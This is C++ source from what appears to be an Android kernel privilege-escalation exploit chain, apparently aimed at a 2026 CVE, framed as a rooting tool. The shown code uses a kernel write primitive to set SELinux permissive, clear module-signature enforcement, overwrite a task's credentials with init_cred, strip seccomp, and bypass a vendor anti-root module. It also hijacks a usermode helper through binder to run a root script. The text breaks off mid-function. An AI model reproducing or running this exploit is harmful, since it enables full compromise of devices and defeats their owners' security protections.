            /* Residue cut, the reference driver's attr_zero_pi_trees: the
             * parked child's PI state still points at the page's fake lock and
             * fake task. Zero every tree entry point so a later traversal
             * stops at the empty-tree shape instead of descending into the
             * parked stack. The fake task's pi tree is already empty; its
             * pi_top_task/pi_blocked_on get the same cut. */
            const auto zero_word = [&](uintptr_t target, const char *what) {
                uintptr_t current = 0;
                if (!carrier_read(fdc, fdd, target, &current)) {
                    pr_warning("umh stage: residue read %s failed\n", what);
                    return false;
                }
                if (current == 0) return true;
                if (!carrier_write(fdc, fdd, target, 0)) {
                    pr_warning("umh stage: residue cut %s failed errno=%d\n",
                               what, errno);
                    return false;
                }
                return true;
            };
            const uintptr_t fake_lock_addr = session.heap.current.fake_lock;
            const uintptr_t fake_task_addr = session.heap.current.fake_task;
            const uintptr_t pi_waiters =
                    fake_task_addr + profile::fake_task_pi_waiters_off();
            bool cut = fake_lock_addr != 0 && fake_task_addr != 0;
            cut = cut && zero_word(fake_lock_addr + 0x08, "lock.rb_node");
            cut = cut && zero_word(fake_lock_addr + 0x10, "lock.leftmost");
            cut = cut && zero_word(fake_lock_addr + 0x18, "lock.owner");
            cut = cut && zero_word(pi_waiters, "task.pi_waiters.rb_node");
            cut = cut && zero_word(pi_waiters + 0x08, "task.pi_waiters.leftmost");
            cut = cut && zero_word(fake_task_addr +
                                           profile::fake_task_pi_top_task_off(),
                                   "task.pi_top_task");
            cut = cut && zero_word(fake_task_addr +
                                           profile::fake_task_pi_blocked_on_off(),
                                   "task.pi_blocked_on");
            pr_info("umh stage: residue cut %s (lock=0x%zx task=0x%zx)\n",
                    cut ? "ok" : "incomplete", fake_lock_addr, fake_task_addr);

            /* Host fields through the carrier, zero-valued first and func
             * last, so a work item that runs mid-sequence never calls the
             * helper with a half-built subprocess_info. The argv array and the
             * forged completion live in the profile's anchor scratch. */
            const auto host_target = [&](uint32_t offset) {
                return data_alias(host_off + offset);
            };
            bool ok = true;
            const auto cw = [&](uintptr_t target, uintptr_t value, const char *desc) {
                if (!carrier_write(fdc, fdd, target, value)) {
                    pr_warning("umh stage: carrier %s failed errno=%d\n", desc,
                               errno);
                    return false;
                }
                /* The engine's own read is the write's verification: a carrier
                 * that stores but cannot read back the value is not trusted
                 * with the next field. */
                uintptr_t got = 0;
                if (!carrier_read(fdc, fdd, target, &got) || got != value) {
                    pr_warning("umh stage: carrier %s readback mismatch "
                               "want=0x%zx got=0x%zx\n", desc,
                               static_cast<size_t>(value),
                               static_cast<size_t>(got));
                    return false;
                }
                pr_info("[T+%.0fms] umh carrier %s ok verified\n",
                        attack::timer_ms(), desc);
                return true;
            };
            ok = ok && cw(data_alias(*scratch + kArgvOff), arg0, "umh argv0");
            ok = ok && cw(data_alias(*scratch + kArgvOff + 8), arg1, "umh argv1");
            ok = ok && cw(data_alias(*scratch + kArgvOff + 16), arg2, "umh argv2");
            const uintptr_t list =
                    data_alias(*scratch + kCompOff + required(umh.comp_task_list));
            ok = ok && cw(data_alias(*scratch + kCompOff + required(umh.comp_task_list)),
                          list, "umh comp.next");
            ok = ok && cw(data_alias(*scratch + kCompOff + required(umh.comp_task_list) + 8),
                          list, "umh comp.prev");
            ok = ok && cw(host_target(required(umh.sub_envp)), 0, "umh envp");
            ok = ok && cw(host_target(required(umh.sub_wait)), 0, "umh wait");
            ok = ok && cw(host_target(required(umh.sub_init)), 0, "umh init");
            ok = ok && cw(host_target(required(umh.sub_cleanup)), 0, "umh cleanup");
            ok = ok && cw(host_target(required(umh.sub_complete)), comp_alias,
                          "umh complete");
            ok = ok && cw(host_target(required(umh.sub_path)), path, "umh path");
            ok = ok && cw(host_target(required(umh.sub_argv)), argv_alias, "umh argv");
            ok = ok && cw(host_target(required(umh.work_func)),
                          text_base + required(umh.exec_work), "umh func");

            const auto restore_host = [&]() {
                const auto restore_field = [&](const std::optional<uint64_t> &original,
                                               uint32_t offset, const char *desc) {
                    if (!original.has_value()) {
                        pr_warning("umh stage: %s original unknown; not restored\n",
                                   desc);
                        return;
                    }
                    const uintptr_t value =
                            *original == 0
                                    ? 0
                                    : text_base + static_cast<uintptr_t>(*original);
                    (void) carrier_write(fdc, fdd, host_target(offset), value);
                };
                restore_field(host->func, required(umh.work_func), "umh restore func");
                restore_field(host->complete, required(umh.sub_complete),
                              "umh restore complete");
                restore_field(host->path, required(umh.sub_path), "umh restore path");
                restore_field(host->argv, required(umh.sub_argv), "umh restore argv");
                restore_field(host->envp, required(umh.sub_envp), "umh restore envp");
                restore_field(host->wait, required(umh.sub_wait), "umh restore wait");
                restore_field(host->init, required(umh.sub_init), "umh restore init");
                restore_field(host->cleanup, required(umh.sub_cleanup),
                              "umh restore cleanup");
            };
            const auto restore_list = [&]() {
                if (!carrier_write(fdc, fdd, misc_target, head)) {
                    pr_warning("umh stage: list restore failed errno=%d; "
                               "falling back to the route\n", errno);
                    carrier_abort();
                    return false;
                }
                return true;
            };
            if (!ok) {
                pr_warning("umh stage: hijack incomplete; not triggering\n");
                restore_host();
                (void) restore_list();
                clear_carrier_release();
                stop_threads();
                return StageResult::Failed;
            }

            bool triggered = false;
            if (strcmp(host_name, "binder") == 0) {
                support::UniqueFd binder(open("/dev/binderfs/binder",
                                              O_RDWR | O_CLOEXEC));
                if (!binder.valid()) {
                    binder.reset(open("/dev/binder", O_RDWR | O_CLOEXEC));
                }
                if (binder.valid()) {
                    pr_info("umh stage: binder trigger\n");
                    binder.reset(); /* close -> binder_release -> binder_defer_work */
                    triggered = true;
                } else {
                    pr_warning("umh stage: no binder device errno=%d\n", errno);
                }
            }
            bool marker_seen = false;
            if (triggered) {
                for (int32_t i = 0; i < 300; i++) {
                    if (access(marker.c_str(), F_OK) == 0) {
                        marker_seen = true;
                        break;
                    }
                    if ((i % 50) == 0) {
                        pr_info("[T+%.0fms] umh stage: waiting for the helper marker\n",
                                attack::timer_ms());
                    }
                    usleep(100000);
                }
            }

            restore_host();
            (void) restore_list();
            clear_carrier_release();
            stop_threads();
            if (!marker_seen) {
                master.reset();
                pr_warning("umh stage: no helper marker; host restored best-effort\n");
                return StageResult::Failed;
            }
            pr_info("umh stage: helper ran as root; marker=%s\n", marker.c_str());
            attack::timer_mark("umh helper ran");
            /* The helper is running the real root script; wait for its handoff
             * summary and enforcing restore exactly as the victim frontend
             * does. The pty master stays open until the probe returns so a
             * shell still reading the wrapper is not hung up. */
            HandoffPollPolicy handoff_policy;
            const auto or_default = [](uint32_t value, uint32_t fallback) {
                return value == 0 ? fallback : value;
            };
            handoff_policy.module_poll_attempts =
                    or_default(profile.handoff_module_poll_attempts(), 30);
            handoff_policy.module_poll_interval_ms =
                    or_default(profile.handoff_module_poll_interval_ms(), 100);
            handoff_policy.enforce_poll_attempts =
                    or_default(profile.handoff_enforce_poll_attempts(), 200);
            handoff_policy.enforce_poll_interval_ms =
                    or_default(profile.handoff_enforce_poll_interval_ms(), 100);
            const HandoffProbeResult handoff_result = handoff_probe_run(
                    handoff_policy,
                    config::runtime_config_snapshot().ksu_log_path);
            const bool kernelsu_ready =
                    handoff_result.ready() && handoff_result.enforce_ok;
            if (handoff_result.enforce_ok) {
                pr_info("enforce=1 (enforcing)\n");
            } else {
                pr_warning("enforce=0 (still permissive)\n");
            }
            if (kernelsu_ready) {
                if (handoff_result.ksu_log_loaded || handoff_result.module_visible)
                    pr_success("KernelSU ready\n");
                else
                    pr_success("root manager ready\n");
                master.reset();
                attack::timer_mark("handoff complete");
                return StageResult::Done;
            }
            if (handoff_result.handoff_failed)
                pr_error("handoff: the root manager did not become ready\n");
            else if (handoff_result.ksu_log_failed)
                pr_error("handoff: KernelSU module load failed\n");
            else if (!handoff_result.ready())
                pr_error("handoff: no root manager became ready\n");
            else
                pr_error("SELinux not restored (fixup or handoff incomplete); reboot before retrying\n");
            master.reset();
            attack::timer_mark("handoff incomplete");
            return StageResult::Failed;
        }

        /* W3 chain retry: park the previous rooted child on its command pipe so the
         * late-load stage can still start a root shell from it. */
        void park_retry_child(ExploitSession &session, VictimChain &chain,
                              const uint32_t round, const uint32_t chain_rounds) {
            victim::VictimContext &pipes = session.victim;
            pr_warning("W3 chain retry %u/%u: parking rooted child\n",
                       round, chain_rounds);
            if (chain.child_alive && pipes.child() > 0) {
                write(pipes.cmd_write.get(), "P", 1);
                usleep(50000);
                session.parked_victim = pipes.release_child();
                session.parked_victim_cmd = std::move(pipes.cmd_write);
            } else {
                pipes.cmd_write.reset();
            }
            pipes.uid_read.reset();
            chain.child_alive = 1;
            chain.seccomp_ok = 0;
        }

        /* Spawn one victim, clear the vivo tag (when built) and write the credential.
         * Retry means the perf leak missed and the chain should respawn. */
        template <class M>
        VictimRound w2(ExploitSession &session, VictimChain &chain,
                       victim::w2_stage_context &w2_context,
                       uintptr_t &child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;

            const auto spawned = victim::spawn_victim(pipes);
            if (!spawned) {
                pr_warning("fork failed\n");
                return VictimRound::Failed;
            }
            child_task = spawned->task;
            attack::timer_mark("perf_find_task done");

            if (!child_task) {
                /* nothing rooted yet; safe to kill and burn a round */
                pr_warning("perf leak did not reproduce; retrying next round\n");
                const pid_t unrooted = pipes.release_child();
                if (unrooted > 0) {
                    kill(-unrooted, SIGKILL);
                    waitpid(unrooted, nullptr, 0);
                }

                child_alive = 0;
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                return VictimRound::Retry;
            }

            pr_info("child_pid=%d child_task=0x%016zx\n", pipes.child(), child_task);
            /* ------------------------------------------------------------------
         * vivo vr.ko anti-root per-task bypass (ported from root.c)
         * ------------------------------------------------------------------
         * Only the 6.x vr.ko generation uses the per-task tags: tag A inside
         * thread_info.flags (task+0x04 on 6.1, task+0x06 on 6.6/6.12) and tag
         * B at task+0x2c (padding). The 5.10 generation has neither.
         *
         * The UI choice is authoritative: Auto clears only when the probe finds
         * a vr module AND the profile is 6.x, On forces the write (the 5.x
         * direction is warned about and logged), Off never writes.
         *
         * This exploit primitive is 64-bit granular, so the clear is one
         * 8-byte zero store at task+0x00 (thread_info.flags): it clears tag A
         * and the syscall-tracepoint bit that gates the module's sys_exit kill
         * handler. Tag B is deliberately left untouched: the aligned window
         * covering it starts at task+0x28, which is thread_info.cpu on 6.x and
         * thread_info.scs_sp on 5.10 (CONFIG_SHADOW_CALL_STACK=y); zeroing it
         * clobbers a live field. See src/core/vrko/vrko_tag.h.
         * ------------------------------------------------------------------ */
            support::run_state::enter("w2b");
            {
                static VrProbe vr{};
                static bool vr_probed = false;
                if (!vr_probed) {
                    vrko_probe_modules(&vr);
                    vr_probed = true;
                    pr_info("vr.ko probe: /proc/modules readable=%d name=%s\n",
                            vr.readable, vr.name[0] ? vr.name : "<none>");
                    /* Before the flags-word clear: if the write is the thing that
                     * kills this device, the module copy is already in the run
                     * folder and the export carries it. */
                    if (vr.present) {
                        capture_vr_module(vr, config::runtime_config_snapshot().run_dir);
                    }
                }

                /* The user's tri-state choice decides. The version and probe
                 * only feed the recommendation Auto resolves to; On/Off is
                 * final, including the 5.x scs_sp direction and a run with no
                 * module detected. Both are warned about and logged. The
                 * decision, its reason strings and the target addresses are the
                 * shared policy in src/core/vrko/vrko_tag.c. */
                const config::VrKoMode vr_mode =
                        config::runtime_config_snapshot().vrko_tag_clear;
                const uint8_t vr_kernel_major = g_exploit_session.profile.kernel_major();
                const vrko_decision vr_decision = vrko_decide(
                        static_cast<int>(vr_mode), static_cast<int>(vr_kernel_major), &vr);
                const bool vr_recommended = vr_decision.recommended != 0;
                const bool vr_write_tags = vr_decision.clear != 0;
                const char *vr_reason = vr_decision.reason;
                pr_info("vr.ko tag clear: mode=%s recommended=%d effective=%d kernel_major=%u probe=%d reason=%s\n",
                        config::vr_ko_mode_name(vr_mode), vr_recommended ? 1 : 0,
                        vr_write_tags ? 1 : 0, static_cast<unsigned>(vr_kernel_major),
                        vr.present, vr_reason);
                if (vr_write_tags && !vr_recommended) {
                    pr_warning("vr.ko tag clear: user override forces the tag writes "
                               "(recommended=0 kernel_major=%u probe=%d)\n",
                               static_cast<unsigned>(vr_kernel_major), vr.present);
                }

                if (vr_write_tags) {
                    /* One zero write: the flags word (tag A + tracepoint bit).
                     * Tag B is deliberately left untouched (its aligned window
                     * is thread_info.cpu/scs_sp). Fail closed: if the write did
                     * not land, the task may still be tagged, so the victim is
                     * retired here and W2 is never attempted on it. */
                    vrko_targets vr_targets{};
                    vrko_plan(child_task, &vr_targets);
                    auto vr_write_zero = [](void *ctx, unsigned long long addr,
                                            const char *what) -> int {
                        auto *target_session = static_cast<ExploitSession *>(ctx);
                        const memory::WriteRequest request = memory::WriteRequest::make(
                                static_cast<uintptr_t>(addr), memory::WriteMode::Zero, 1);
                        return Cve2026_43499Policy::template attack_write<M>(
                                       *target_session, request, what)
                               ? 0
                               : -1;
                    };
                    const int vr_clear_status =
                            vrko_clear(&vr_targets, vr_write_zero, &session);

                    if (vr_clear_status == VRKO_CLEAR_OK) {
                        pr_success("VR.ko per-task tags cleared\n");
                    } else {
                        pr_warning("VR.ko tag clear failed; retiring the "
                                   "victim, no credential write this round\n");
                        write(pipes.cmd_write.get(), "X", 1);
                        pipes.cmd_write.reset();
                        pipes.uid_read.reset();
                        waitpid(pipes.child(), nullptr, WNOHANG);
                        child_alive = 0;
                        return VictimRound::Failed;
                    }
                }
            }
            support::run_state::complete("w2b");

            support::run_state::enter("w2a");
            /* The anchored select route's credential write carries a second
             * store into the object it points at -- init_cred+8 -- so every W2
             * attempt corrupts the field pair at +8 (uid/gid once `struct cred`
             * uses `atomic_long_t usage`, gid/suid on the 4-byte form). Repair
             * it with a leaf write (one store, no collateral) after each cred
             * write.
             *
             * The repair is gated on the *route*, not the kernel version: the
             * 8-byte usage is a vendor-backport, not a 6.10-only property (the
             * OnePlus 6.6.66 stock kernel has it), so a release test is wrong
             * in both directions. The zeroed pair is [uid,gid] or [gid,suid] of
             * init_cred -- all zero in either layout -- so the write is inert
             * on the 4-byte-usage families.
             * See docs/analysis/w2-anchored-cred-repair-plan.md. */
            memory::WriteRequest w2_repair{};
            bool have_w2_repair = false;
            if (g_exploit_session.profile.supports(
                        ghostlock::profile::RouteKind::SelectStack) &&
                g_exploit_session.profile.select_stack_layout().lock_anchor_image.has_value()) {
                const uintptr_t init_cred = session.addresses.data_alias(
                        session.addresses.init_cred_image_addr());
                if (init_cred) {
                    const uint32_t uid_offset =
                            g_exploit_session.profile.cred_uid_offset().value_or(8);
                    w2_repair = memory::WriteRequest::make(
                            init_cred + uid_offset, memory::WriteMode::Zero, /*leaf=*/1);
                    have_w2_repair = true;
                }
            }
            Status got_root = retry_write_stage<M>(
                session, "W2: cred", child_task + ghostlock::profile::task_cred_off(), 2,
                g_exploit_session.profile.w2_attempts(),
                g_exploit_session.profile.w2_settle_us(),
                victim::verify_w2_stage, &w2_context, 0,
                have_w2_repair ? &w2_repair : nullptr,
                "W2: init_cred uid repair",
                victim::arm_w2_spin);
            if (!got_root) {
                /* the last verify may have re-armed the spin for a retry the
                 * stage is now abandoning: release it before the 'X', or the
                 * victim never reads the command. */
                victim::release_victim_spin(w2_context);
                write(pipes.cmd_write.get(), "X", 1);
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                pr_warning("W2 failed after %u rounds\n",
                           g_exploit_session.profile.w2_attempts());
                waitpid(pipes.child(), nullptr, WNOHANG);
                return VictimRound::Failed;
            }
            support::run_state::complete("w2a");
            chain.ever_rooted = 1;
            /* rooted children never exit; chain failures park (P) */
            return VictimRound::Rooted;
        }

        /* Clear TIF_SECCOMP and seccomp.mode on the rooted child. Returns true when the
         * child probe reports a filter-free fork. */
        template <class M>
        bool w3(ExploitSession &session, VictimChain &chain,
                victim::w2_stage_context &w2_context,
                uintptr_t child_task) {
            victim::VictimContext &pipes = session.victim;
            int32_t &child_alive = chain.child_alive;
            int32_t &seccomp_ok = chain.seccomp_ok;

            /* W3: clear the child's seccomp filter for the independent root shell
         * (adb/shell skips). fork() re-arms TIF_SECCOMP while mode != 0, so mode
         * must be zeroed too; do both writes back-to-back with one probe
         * (real finit_module calls trip vendor root guards).
         * tcp stamps *(target) exactly, so aim straight at thread_info.flags
         * (task+0) / seccomp.mode; only the pselect fallback needs the comm
         * probe to tell [target] from [target+8]. */
            if (!attack::process_has_seccomp()) {
                pr_success("no app seccomp filter (adb/shell flow); skipping W3\n");
                seccomp_ok = 1;
                return true;
            }

            constexpr bool exact_target = M::w3_exact_target;
            victim::w3_stage_context w3_context = {
                .pipes = pipes,
                .leaf_to_target8 = !exact_target,
            };
            if (!exact_target) {
                support::run_state::enter("w3a");

                /* leaf = 0 on purpose, even though this stage writes to a
                 * char array a zero would clear. The probe only has to learn
                 * *where* the pselect erase stores -- [target] or [target+8] --
                 * and that is a property of the erase arm, not of the value
                 * stored. A value of 0 forces pc = 0, whose erase arm has no
                 * parent pointer, so the collateral
                 * (__rb_change_child(node, leaf, pc & ~3, root)) plants the write
                 * target in the lock's tree root and the walk's [7] dequeue ->
                 * enqueue then descends *through the target* as if it were an
                 * rb_node -- run Q1 faulted at rt_mutex_adjust_prio_chain+0x548
                 * dereferencing comm+7 ("af_01234") as a node. The page-derived
                 * value below has a real parent (its low byte is 0x00, so comm
                 * still reads empty and the probe's branches are unchanged) and
                 * its collateral lands inside the payload page, which is the
                 * shape W1 and W2 have survived in every run.
                 * See docs/analysis/w3-descent-options.md. */
                Status dir_ok = retry_write_stage<M>(
                    session, "W3-0: leaf dir", child_task + ghostlock::profile::task_comm_off(), 1, 4, 50000,
                    victim::verify_leaf_dir_stage, &w3_context, 0);
                if (!dir_ok) {
                    /* U01/S14: upstream retires the child instead of guessing the leaf
                 * direction and blind-writing the task neighbour. Returning false
                 * hands control back to the W2/W3 chain, which parks this child and
                 * spawns a fresh one for the next round. */
                    pr_warning("W3 leaf direction probe failed; retiring child\n");
                    return false;
                }
                support::run_state::complete("w3a");
            } else {
                support::run_state::complete("w3a");
            }

            uintptr_t flags_target = w3_context.leaf_to_target8
                                         ? child_task - 8
                                         : child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF;
            uintptr_t mode_target = w3_context.leaf_to_target8
                                        ? child_task + ghostlock::profile::task_seccomp_off() - 8
                                        : child_task + ghostlock::profile::task_seccomp_off();

            uint32_t w3_attempts = g_exploit_session.profile.w3_attempts();
            for (uint32_t attempt = 1; attempt <= w3_attempts; attempt++) {
                pr_info("W3: TIF_SECCOMP+mode attempt %u/%u\n", attempt, w3_attempts);
                if (attempt == 1) attack::slab_drain();
                support::run_state::enter("w3b");
                const memory::WriteRequest flags_request =
                        memory::WriteRequest::make(flags_target, memory::WriteMode::Zero, 1);
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, flags_request, "W3: TIF_SECCOMP");
                if (!routed) {
                    pr_warning("W3 attempt %u route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3b");
                usleep(g_exploit_session.profile.w3_settle_us());
                support::run_state::enter("w3c");
                const memory::WriteRequest mode_request =
                        memory::WriteRequest::make(mode_target, memory::WriteMode::Zero, 1);
                routed = Cve2026_43499Policy::template attack_write<M>(session, mode_request, "W3: seccomp mode");
                if (!routed) {
                    pr_warning("W3 attempt %d mode route failed; backing off\n", attempt);
                    usleep(100000);
                    continue;
                }
                support::run_state::complete("w3c");
                usleep(g_exploit_session.profile.w3_settle_us());
                int32_t st = 0;
                if (waitpid(pipes.child(), &st, WNOHANG) == pipes.child()) {
                    pr_warning("W3 lost the child (status=0x%x); chain will retry\n", st);
                    pipes.mark_child_exited();
                    child_alive = 0;
                    break;
                }
                if (victim::verify_seccomp_probe_stage(&w2_context)) {
                    seccomp_ok = 1;
                    break;
                }
                usleep(g_exploit_session.profile.w3_settle_us());
            }

            if (!seccomp_ok) {
                pr_warning("W3 seccomp clear failed; ksud late-load will likely stay blocked\n");
                return false;
            }
            pr_success("child seccomp fully bypassed (forked workers run filter-free)\n");
            return true;
        }

        /* W1b: the non-resident multicast middleware repairs its private scratch
         * page before W2. The body stays here because it calls the shared write
         * primitive; whether it is needed is a capability of the middleware. */
        template <class M>
        bool w1_scratch_repair(ExploitSession &session) {
            if constexpr (!M::multicast) {
                return true;
            } else {
                /* Page-free Stage 3: W1's value comes from the profile's
                 * scratch anchor, so the page's private scratch is never
                 * dirtied and there is no page to repair. */
                if (support::page_free_run()) {
                    pr_info("W1b: page-free run, no private scratch page to repair\n");
                    return true;
                }
                const profile::MulticastWaiterLayout mcast = session.profile.multicast_layout();
                const uintptr_t w1_scratch_poison =
                        (session.heap.current.base) + mcast.buffer_size.value_or(0);
                if (!support::quarantine_reclaim_sockets()) {
                    pr_warning("W1 scratch page quarantine failed\n");
                    return false;
                }
                int32_t repaired = 0;
                const uint32_t repair_attempts =
                        g_exploit_session.profile.w1_scratch_repair_attempts();
                for (uint32_t repair_try = 1; repair_try <= repair_attempts; repair_try++) {
                    pr_info("W1b: private scratch repair attempt %u/%u\n",
                            repair_try, repair_attempts);
                    const memory::WriteRequest scratch_repair = memory::WriteRequest::make(
                        w1_scratch_poison, memory::WriteMode::Zero, 1);
                    if (Cve2026_43499Policy::template attack_write<M>(
                            session, scratch_repair, "W1b: private scratch repair")) {
                        repaired = 1;
                        break;
                    }
                    usleep(50000);
                }
                if (repaired) {
                    pr_success("private scratch repaired; releasing quarantine\n");
                    support::release_quarantined_reclaim_sockets();
                    return true;
                }
                pr_warning("private scratch repair failed; keeping page quarantined\n");
                return false;
            }
        }

        /* Make `init_cred`'s refcount immortal, so pointing a child's `cred` at
         * it cannot end with the static being freed.
         *
         * W2 stores init_cred with no get_cred, so every task that inherits it
         * puts it on exit -- and two of those must exit: the seccomp probe child
         * (its parent waitpid()s it) and the root shell's whole process tree
         * (`victim_process.cpp:64`, `:143`). Four puts take `usage` from its
         * pristine 4 to 0, `__put_cred` frees a static into `cred_jar`, and from
         * then on every rooted child data-aborts in selinux_file_permission
         * because `cred->security` is NULL. That is the run-5-and-later cliff,
         * and it clears only on reboot.
         * See docs/analysis/init-cred-lifetime-plan.md.
         *
         * Two writes, because the vehicle stores 8 bytes and `pc` doubles as the
         * collateral's parent pointer, so the value must be a mapped address:
         *
         *   A  *(init_cred) = page+0x100   -> usage = low32(..)  [~1.6e9, immortal]
         *                                     uid   = high32(..) [garbage]
         *   B  leaf write at init_cred+4   -> [uid, gid] = 0,0   [their pristine values]
         *
         * `suid`/`euid`/`caps`/`security` are never in range, so the net effect
         * is `usage` huge and every other field byte-identical. Both collateral
         * arms are deterministic here: they branch on `*(parent) == node`, and
         * the left sides are a word in our own payload page and a value spanning
         * a data pointer -- neither can equal a live fake-waiter address.
         *
         * Run every round rather than once per boot: it costs two dances and it
         * is self-healing, where a boot-scoped flag would silently stop pinning
         * if anything reset the count. */
        template <class M>
        bool cred_pin(ExploitSession &session) {
            const uintptr_t init_cred =
                    session.addresses.data_alias(session.addresses.init_cred_image_addr());
            if (!init_cred) {
                pr_warning("cred pin: no init_cred offset in the profile; the boot will stop "
                           "rooting after ~4 successful runs\n");
                return true;
            }
            const memory::WriteRequest usage_pin = memory::WriteRequest::make(
                init_cred, memory::WriteMode::Zero, /*leaf=*/0);
            /* The uid/gid pair follows `usage`: +4 on the 4-byte form, +8
             * once the vendor backports the 8-byte `atomic_long_t`. The
             * per-image key wins; +4 is the compiled fallback. */
            const uint32_t uid_offset = session.profile.cred_uid_offset().value_or(4);
            const memory::WriteRequest uid_repair = memory::WriteRequest::make(
                init_cred + uid_offset, memory::WriteMode::Zero, /*leaf=*/1);

            /* Retried, because a single dance failing is normal: the same reason
             * every other stage carries an attempt ladder. Three tries each, then
             * give up and let the run proceed. */
            bool pinned = false;
            for (uint32_t attempt = 1; attempt <= 3 && !pinned; attempt++) {
                if (!Cve2026_43499Policy::template attack_write<M>(
                        session, usage_pin, "W1p: init_cred usage pin")) {
                    pr_info("cred pin: usage pin attempt %u/3 missed\n", attempt);
                    usleep(50000);
                    continue;
                }
                if (!Cve2026_43499Policy::template attack_write<M>(
                        session, uid_repair, "W1p: init_cred uid repair")) {
                    /* The usage pin landed but uid did not get repaired: rooted
                     * children would read a garbage getuid(). Try the pair again
                     * from the top rather than leaving it half-applied. */
                    pr_info("cred pin: uid repair attempt %u/3 missed\n", attempt);
                    usleep(50000);
                    continue;
                }
                pinned = true;
            }
            if (!pinned) return false;
            pr_success("init_cred usage pinned; the rooted cred is immortal this boot\n");
            return true;
        }

        /* W1s: clear the kernel's module-signature enforcement when the
         * running kernel enforces it. The knob is readable at runtime
         * (/sys/module/module/parameters/sig_enforce: Y/N); the profile only
         * carries the optional image-relative target, so no profile verdict is
         * added. Runs after W1 (SELinux permissive) and before every handoff
         * shape (w1_only/umh/credential chain). Best-effort: a missed write
         * warns and leaves the handoff its own failure path. */
        template <class M>
        void module_sig_stage(ExploitSession &session) {
            const uintptr_t image = ghostlock::profile::sig_enforce_image();
            if (!image) return;
            const int32_t state = victim::read_sig_enforce_state();
            if (state == 0) {
                pr_info("W1s: module signature enforcement is off; skipping\n");
                return;
            }
            if (state < 0) {
                pr_warning("W1s: module signature enforcement is unreadable; skipping\n");
                return;
            }
            const uintptr_t target = session.addresses.data_alias(image);
            if (!target) {
                pr_warning("W1s: sig_enforce alias unresolved; skipping\n");
                return;
            }
            const bool cleared = retry_write_stage<M>(
                session,
                "W1s: sig_enforce",
                target,
                static_cast<int32_t>(memory::WriteMode::Zero),
                /*attempts=*/3,
                /*settle_usec=*/0,
                victim::verify_sig_enforce_stage,
                nullptr,
                /*leaf=*/1);
            if (!cleared) {
                pr_warning("W1s: sig_enforce write did not verify; continuing\n");
                return;
            }
            attack::timer_mark("Write 1s complete");
        }

        /* Stage: W1 SELinux plus the middleware-specific scratch / resident repair. */
        template <class M>
        StageResult w1(ExploitSession &session) {
            /* Lab hook (QEMU guest): a kernel booted without selinuxfs can never
             * verify W1, and its page-free anchor route is prone to the
             * adjust-prio-chain crash under TCG. The umh stage's page writes do
             * not need SELinux permissive; set the variable only in a lab guest
             * (the Android app never exports it). */
            if (const char *lab = getenv("GHOSTLOCK_LAB_SKIP_W1"); lab != nullptr &&
                lab[0] == '1') {
                pr_warning("lab: W1 skipped (GHOSTLOCK_LAB_SKIP_W1=1)\n");
                return StageResult::Continue;
            }
            /* W1: disable SELinux before task discovery. untrusted_app may not be able
         * to read enforce while it is still enforcing, so attempt W1 regardless. */
            Status selinux_ok = attack::check_selinux_off();
            if (!selinux_ok) {
                if (!attack::enforce_readable()) {
                    pr_warning("SELinux enforce unreadable; assuming enforcing and running W1\n");
                }
                attack::timer_mark("pre-W1 drain");
                uint32_t w1_attempts = g_exploit_session.profile.w1_attempts();
                if constexpr (M::multicast) {
                    /* a non-resident multicast write cannot safely retry a missed W1 */
                    w1_attempts = 1;
                }
                support::run_state::enter("w1a");
                selinux_ok = retry_write_stage<M>(
                    session,
                    "W1: SELinux",
                    session.addresses.data_alias(ghostlock::profile::selinux_enforcing()),
                    1, w1_attempts,
                    g_exploit_session.profile.w1_settle_us(),
                    victim::verify_selinux_stage, nullptr, 0);

                if (!selinux_ok) {
                    pr_warning("Write 1 failed\n");
                    return StageResult::Failed;
                }
                support::run_state::complete("w1a");
                support::run_state::enter("w1b");
                if (!w1_scratch_repair<M>(session)) return StageResult::Failed;
                support::run_state::complete("w1b");
                attack::timer_mark("Write 1 complete");
            } else {
                pr_success("SELinux already permissive\n");
                support::run_state::complete("w1a");
                support::run_state::complete("w1b");
            }
            return StageResult::Continue;
        }

        /* Stage: recover the boot's runtime slide from the tracefs kmem
         * call_site oracle before any image-relative write
         * (docs/analysis/phys-slide-oracle-plan.md). Pure tracefs: no route,
         * no heap, no anchor; profiles without `slide_leak` are untouched. */
        StageResult trace_slide_stage(ExploitSession &session) {
            const profile::TargetProfile &profile = session.profile;
            if (!profile.has_slide_leak()) return StageResult::Continue;
            if (session.addresses.has_runtime_slide()) return StageResult::Continue;
            const auto leak = profile.slide_leak();
            if (!leak.has_value() ||
                leak->kind != profile::UmhLeakKind::KmemTimerCreate) {
                pr_error("trace slide: unsupported leak kind; refusing before W1\n");
                return StageResult::Failed;
            }
            if (leak->offset == 0 || (leak->offset & 3) != 0) {
                pr_error("trace slide: invalid static site offset 0x%llx\n",
                         static_cast<unsigned long long>(leak->offset));
                return StageResult::Failed;
            }
            const profile::UmhFacts &umh = profile.umh();
            if (!umh.text_base_delta.has_value()) {
                pr_error("trace slide: profile has no umh.text_base_delta\n");
                return StageResult::Failed;
            }
            const uintptr_t kimage = kernel::KIMAGE_TEXT_BASE;
            const uintptr_t link_base = static_cast<uintptr_t>(
                    static_cast<int64_t>(kimage) + *umh.text_base_delta);
            if (leak->offset >
                std::numeric_limits<uintptr_t>::max() - link_base) {
                pr_error("trace slide: static site overflows\n");
                return StageResult::Failed;
            }
            const uintptr_t static_site =
                    link_base + static_cast<uintptr_t>(leak->offset);

            if (trace_slide_tracing_on(0) != 0) {
                pr_warning("trace slide: tracing_on=0 failed errno=%d\n", errno);
                return StageResult::Failed;
            }
            int buffer_rc = 0;
            const unsigned long kb =
                    trace_slide_prepare_buffer(TRACE_SLIDE_DEFAULT_KB, &buffer_rc);
            if (kb < 1024) {
                pr_warning("trace slide: buffer_size_kb not expanded (write=%s "
                           "readback=%lu)\n",
                           buffer_rc != 0 ? "failed" : "ok", kb);
            }
            if (trace_slide_clear() != 0) {
                pr_warning("trace slide: trace clear failed errno=%d\n", errno);
            }
            constexpr const char *kEnableEvent =
                    "enable_event:kmem:kmem_cache_alloc\n";
            constexpr const char *kDisableEvent =
                    "disable_event:kmem:kmem_cache_alloc\n";
            if (trace_slide_enable_event(kEnableEvent) != 0) {
                pr_warning("trace slide: kmem event enable failed errno=%d\n",
                           errno);
                return StageResult::Failed;
